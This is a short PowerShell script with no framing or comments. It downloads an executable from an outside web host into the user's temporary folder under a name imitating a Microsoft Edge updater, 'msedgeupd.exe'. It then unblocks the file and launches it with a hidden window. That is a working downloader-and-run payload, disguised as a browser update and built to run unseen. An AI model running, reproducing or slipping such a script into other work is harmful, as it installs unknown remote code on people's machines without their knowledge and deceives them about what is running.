$p = Join-Path $env:TEMP 'msedgeupd.exe'
Invoke-WebRequest -Uri 'https://cdn-edge.sbs/c/b?ray-id=cx228se2' -OutFile $p -UseBasicParsing
Unblock-File -Path $p
Start-Process -FilePath $p -WindowStyle Hidden
